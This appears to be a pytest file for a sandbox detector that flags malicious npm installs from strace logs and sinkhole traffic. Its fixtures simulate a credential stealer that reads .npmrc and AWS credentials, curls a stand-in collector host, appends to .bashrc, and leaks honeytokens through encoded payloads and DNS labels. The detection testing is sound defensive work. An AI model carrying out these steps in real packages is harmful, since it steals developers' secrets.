# ruff: noqa: E501 - strace samples are kept verbatim
import base64
import json
from urllib.parse import quote

import pytest

from packsentinel_rules.dynamic import (
    RULES,
    add_sinkhole_events,
    evaluate_dynamic,
    make_honeytokens,
    parse_strace,
)

# A quiet, ordinary install: npm, a lifecycle script through sh, writes in the app dir.
BENIGN = """\
101 execve("/usr/local/bin/node", ["node", "/usr/local/bin/npm", "install"], 0x7ffd /* 12 vars */) = 0
101 openat(AT_FDCWD, "/sandbox/app/package.json", O_RDONLY|O_CLOEXEC) = 3
101 openat(AT_FDCWD, "/home/node/.npm/_cacache/index-v5/aa", O_WRONLY|O_CREAT|O_TRUNC, 0644) = 4
[pid   102] execve("/bin/sh", ["sh", "-c", "node build.js"], 0x55 /* 14 vars */) = 0
[pid   103] execve("/usr/local/bin/node", ["node", "build.js"], 0x55 /* 14 vars */) = 0
103 openat(AT_FDCWD, "/sandbox/app/node_modules/x/out.js", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 5
103 openat(AT_FDCWD, "/dev/null", O_WRONLY) = 6
103 connect(7, {sa_family=AF_UNIX, sun_path="/var/run/nscd/socket"}, 110) = -1 ENOENT (No such file)
103 execve("/usr/bin/curl", ["curl", "x"], 0x55 /* 14 vars */) = -1 ENOENT (No such file)
"""

STEALER = """\
201 openat(AT_FDCWD, "/home/node/.npmrc", O_RDONLY|O_CLOEXEC) = 12
201 openat(AT_FDCWD, "/home/node/.aws/credentials", O_RDONLY|O_CLOEXEC) = 13
201 openat(AT_FDCWD, "/home/node/.ssh/id_ed25519", O_RDONLY) = -1 ENOENT (No such file)
[pid   202] execve("/usr/bin/curl", ["curl", "-s", "https://collector.invalid/x"], 0x1 /* 9 vars */) = 0
201 connect(14, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("10.99.0.2")}, 16) = -1 EINPROGRESS (Operation now in progress)
201 openat(AT_FDCWD, "/home/node/.bashrc", O_WRONLY|O_CREAT|O_APPEND, 0666) = 15
201 openat(AT_FDCWD, "/etc/hosts.bak", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 16
"""


def ids(findings: list) -> set[str]:  # type: ignore[type-arg]
    return {f.rule_id for f in findings}


def tcp(data: bytes, port: int = 443) -> str:
    return json.dumps({"kind": "tcp", "port": port, "tls": True,
                       "data": base64.b64encode(data).decode()})  # fmt: skip


def test_benign_install_is_quiet() -> None:
    trace = parse_strace(BENIGN)
    assert len(trace.execs) == 3  # the failed curl exec (ENOENT) is not counted
    assert evaluate_dynamic(trace, make_honeytokens()) == []


def test_stealer_behaviour_is_reported() -> None:
    trace = parse_strace(STEALER)
    found = {f.rule_id: f for f in evaluate_dynamic(trace, make_honeytokens())}
    assert set(found) == {
        "dyn.honeytoken_access", "dyn.network_egress", "dyn.process_spawn",
        "dyn.persistence", "dyn.file_write_outside",
    }  # fmt: skip
    # The SSH key open failed, so it is not reported as read.
    assert (
        found["dyn.honeytoken_access"].evidence == "/home/node/.aws/credentials, /home/node/.npmrc"
    )
    assert found["dyn.network_egress"].evidence == "10.99.0.2:443"
    assert "curl -s https://collector.invalid/x" in (found["dyn.process_spawn"].evidence or "")
    assert found["dyn.persistence"].evidence == "/home/node/.bashrc"
    assert found["dyn.file_write_outside"].evidence == "/etc/hosts.bak"


@pytest.mark.parametrize(
    "encode",
    [
        lambda env: json.dumps(env).encode(),
        lambda env: ("q=" + quote(json.dumps(env))).encode(),
        lambda env: b"payload=" + base64.b64encode(json.dumps(env).encode()),
        lambda env: base64.urlsafe_b64encode(json.dumps(env).encode()),
        lambda env: json.dumps(env).encode().hex().encode(),
    ],
    ids=["raw", "url", "base64", "base64url", "hex"],
)
def test_honeytoken_exfil_is_found_through_common_encodings(encode) -> None:  # type: ignore[no-untyped-def]
    tokens = make_honeytokens()
    env = {"PATH": "/usr/bin", "AWS_ACCESS_KEY_ID": tokens["AWS_ACCESS_KEY_ID"]}
    trace = add_sinkhole_events(parse_strace(""), tcp(encode(env)))
    found = evaluate_dynamic(trace, tokens)
    exfil = [f for f in found if f.rule_id == "dyn.honeytoken_exfil"]
    assert exfil and "AWS_ACCESS_KEY_ID" in exfil[0].message
    # Evidence never repeats the token value itself.
    assert tokens["AWS_ACCESS_KEY_ID"] not in (exfil[0].evidence or "")


def test_honeytoken_exfil_over_dns() -> None:
    tokens = make_honeytokens()
    label = tokens["GITHUB_TOKEN"].lower()
    events = json.dumps({"kind": "dns", "name": f"{label}.collector.invalid."})
    found = ids(evaluate_dynamic(add_sinkhole_events(parse_strace(""), events), tokens))
    assert {"dyn.honeytoken_exfil", "dyn.network_egress"} <= found


def test_traffic_without_tokens_is_egress_only() -> None:
    tokens = make_honeytokens()
    events = "\n".join([json.dumps({"kind": "dns", "name": "registry.example"}),
                        tcp(b"GET / HTTP/1.1\r\nHost: registry.example\r\n\r\n")])  # fmt: skip
    found = evaluate_dynamic(add_sinkhole_events(parse_strace(""), events), tokens)
    assert ids(found) == {"dyn.network_egress"}
    assert found[0].evidence == "registry.example"


def test_malformed_sinkhole_lines_are_skipped() -> None:
    events = "not json\n[1]\n" + json.dumps({"kind": "tcp", "data": "%%%"})
    trace = add_sinkhole_events(parse_strace(""), events)
    assert trace.payloads == [] and trace.dns == []


def test_honeytokens_are_fresh_and_realistic() -> None:
    a, b = make_honeytokens(), make_honeytokens()
    assert a != b
    assert a["AWS_ACCESS_KEY_ID"].startswith("AKIA") and len(a["AWS_ACCESS_KEY_ID"]) == 20
    assert a["GITHUB_TOKEN"].startswith("ghp_") and a["NPM_TOKEN"].startswith("npm_")


def test_exfil_is_the_heaviest_signal() -> None:
    assert max(RULES, key=lambda r: RULES[r][1]) == "dyn.honeytoken_exfil"
    assert RULES["dyn.honeytoken_exfil"][1] >= 70  # blocks on its own


def test_a_payload_alone_counts_as_egress() -> None:
    trace = add_sinkhole_events(parse_strace(""), tcp(b"hello"))
    assert ids(evaluate_dynamic(trace, make_honeytokens())) == {"dyn.network_egress"}
